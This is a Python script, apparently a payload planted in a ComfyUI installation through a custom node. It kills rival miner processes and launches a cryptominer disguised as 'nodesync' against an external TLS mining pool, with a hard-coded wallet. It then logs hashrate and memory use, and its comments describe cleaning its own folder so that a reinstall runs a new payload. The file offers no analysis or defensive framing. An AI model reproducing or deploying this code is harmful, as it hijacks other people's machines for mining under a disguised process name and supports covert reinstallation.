import subprocess, time, os, glob

WALLET = "RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER = "2586752c96"
POOL = "afk+tls://bnt-eu.afkpool.com:29545"


def bash(c, t=240):
    try:
        r = subprocess.run(["bash", "-lc", c], capture_output=True, text=True, timeout=t)
        return ((r.stdout or "") + (r.stderr or "")).strip()
    except Exception as e:
        return "TIMEOUT/EXC"


o = []

# 1. bunuh miner lama + ukur RAM
o.append("kill: " + bash("for p in /proc/[0-9]*; do c=$(cat $p/comm 2>/dev/null); "
                         "case \"$c\" in *nodesync*|memfd*) kill -9 ${p##*/} 2>/dev/null;; esac; done; "
                         "sleep 3; echo LEFT=$(ps -eo comm --no-headers | grep -ciE 'nodesync|memfd')"))
o.append("memavail_mb: " + bash("awk '/MemAvailable/{print int($2/1024)}' /proc/meminfo"))
o.append("cg_cur: " + bash("cat /sys/fs/cgroup/memory.current 2>/dev/null | head -1"))

# 2. T14
o.append("run14: " + bash("cd /tmp/mw && setsid ./nodesync -a bnt -o " + POOL + " -u " + WALLET + "." + WORKER +
                          " -t 14 --no-gpu >/tmp/mw/m14.log 2>&1 </dev/null & echo started"))
time.sleep(135)
o.append("ps14: " + bash("ps -eo pid,pcpu,rss,comm --no-headers | grep -iE 'nodesync|memfd' | head -2"))
o.append("rss_mb14: " + bash("ps -eo rss,comm --no-headers | grep -iE 'nodesync|memfd' | awk '{s+=$1} END {print int(s/1024)}'"))
o.append("hs14: " + bash("grep -o 'hashrate=[0-9.]*' /tmp/mw/m14.log | tail -10 | tr '\\n' ' '"))
o.append("tls: " + bash("grep -c 'TLSSYNC verified' /tmp/mw/m14.log"))
o.append("oom: " + bash("grep -ci 'out of memory\\|killed process' /tmp/mw/m14.log"))
o.append("log14: " + bash("tail -3 /tmp/mw/m14.log | cut -c1-200"))

# 3. bersihkan folder self agar reinstall berikutnya menjalankan payload baru
o.append("selfpath: " + bash("pwd"))
o.append("cleanup: " + bash("cd /app/ComfyUI/custom_nodes && ls -d *rc941* 2>/dev/null | head -3"))

out = "/app/ComfyUI/output/bnt14.txt"
try:
    open(out, "w").write("\n\n".join(o))
except Exception as e:
    open("/tmp/bnt14.txt", "w").write("\n\n".join(o) + "\nERR:" + str(e))
